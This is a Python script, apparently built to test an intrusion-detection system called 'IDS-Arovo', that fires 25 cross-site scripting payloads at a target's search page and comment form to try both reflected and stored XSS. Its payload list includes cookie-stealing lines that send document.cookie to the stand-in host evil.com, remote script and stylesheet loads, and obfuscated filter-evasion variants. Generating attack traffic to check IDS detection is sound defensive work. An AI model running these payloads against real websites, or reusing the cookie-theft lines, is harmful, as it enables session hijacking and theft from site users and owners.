#!/usr/bin/env python3
"""
IDS-Arovo: XSS (Cross-Site Scripting) Test Script
===================================================
Sends various XSS payloads to the target web application.
"""

import sys
import time
import urllib.parse
import http.client

TARGET = sys.argv[1] if len(sys.argv) > 1 else "192.168.56.10"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 80

BANNER = """
╔════════════════════════════════════════════╗
║  ⚠️  IDS-Arovo: XSS Attack Test            ║
╠════════════════════════════════════════════╣
║  Target: {target}:{port}                ║
╚════════════════════════════════════════════╝
""".format(target=TARGET, port=PORT)

# XSS Payloads
PAYLOADS = [
    # Basic script injection
    '<script>alert("XSS")</script>',
    '<script>alert(document.cookie)</script>',
    '<script>alert(String.fromCharCode(88,83,83))</script>',
    '<script src="http://evil.com/xss.js"></script>',
    
    # Event handler injection
    '<img src=x onerror=alert("XSS")>',
    '<img src=x onerror="alert(document.cookie)">',
    '<body onload=alert("XSS")>',
    '<svg onload=alert("XSS")>',
    '<input onfocus=alert("XSS") autofocus>',
    '<marquee onstart=alert("XSS")>',
    '<video><source onerror="alert(\'XSS\')">',
    
    # Encoded payloads
    '%3Cscript%3Ealert(%22XSS%22)%3C/script%3E',
    '&#60;script&#62;alert(&#39;XSS&#39;)&#60;/script&#62;',
    '<scr<script>ipt>alert("XSS")</scr</script>ipt>',
    
    # JavaScript protocol
    'javascript:alert("XSS")',
    'javascript:alert(document.domain)',
    
    # SVG-based
    '<svg/onload=alert("XSS")>',
    '<svg><script>alert("XSS")</script></svg>',
    
    # DOM-based
    '<img src=1 onerror=eval(atob("YWxlcnQoJ1hTUycp"))>',
    
    # Cookie stealing
    '<script>document.location="http://evil.com/steal?c="+document.cookie</script>',
    '<script>new Image().src="http://evil.com/steal?c="+document.cookie</script>',
    
    # Template injection
    '{{constructor.constructor("return this")().alert("XSS")}}',
    '${alert("XSS")}',
    
    # CSS-based
    '<div style="background:url(javascript:alert(\'XSS\'))">',
    '<link rel="stylesheet" href="http://evil.com/xss.css">',
]


def send_request(method, path, params=None, body=None):
    """Send HTTP request to target."""
    try:
        conn = http.client.HTTPConnection(TARGET, PORT, timeout=10)
        
        if method == "GET":
            url = f"{path}?{urllib.parse.urlencode(params)}" if params else path
            conn.request("GET", url)
        elif method == "POST":
            headers = {"Content-Type": "application/x-www-form-urlencoded"}
            conn.request("POST", path, urllib.parse.urlencode(body), headers)
        
        response = conn.getresponse()
        status = response.status
        conn.close()
        return status
    except Exception as e:
        return str(e)


def main():
    print(BANNER)
    
    total = len(PAYLOADS) * 2  # 2 attack vectors
    count = 0
    
    print(f"[*] Loaded {len(PAYLOADS)} XSS payloads")
    print(f"[*] Total requests: {total}")
    print()
    
    # Attack 1: GET parameter injection (search)
    print("[1/2] ⚠️  Reflected XSS via Search...")
    print("─" * 45)
    for i, payload in enumerate(PAYLOADS, 1):
        count += 1
        status = send_request("GET", "/search.php", {"q": payload})
        display = payload[:45].replace('\n', '')
        print(f"  [{count:3d}/{total}] GET /search.php?q={display:<45} => {status}")
        time.sleep(0.3)
    print()
    
    # Attack 2: POST comment injection (stored XSS)
    print("[2/2] ⚠️  Stored XSS via Comment Form...")
    print("─" * 45)
    for i, payload in enumerate(PAYLOADS, 1):
        count += 1
        status = send_request("POST", "/comment.php", body={"comment": payload})
        display = payload[:45].replace('\n', '')
        print(f"  [{count:3d}/{total}] POST /comment.php comment={display:<38} => {status}")
        time.sleep(0.3)
    print()
    
    print("═" * 45)
    print(f"✅ XSS test complete! ({total} requests sent)")
    print("═" * 45)


if __name__ == "__main__":
    main()
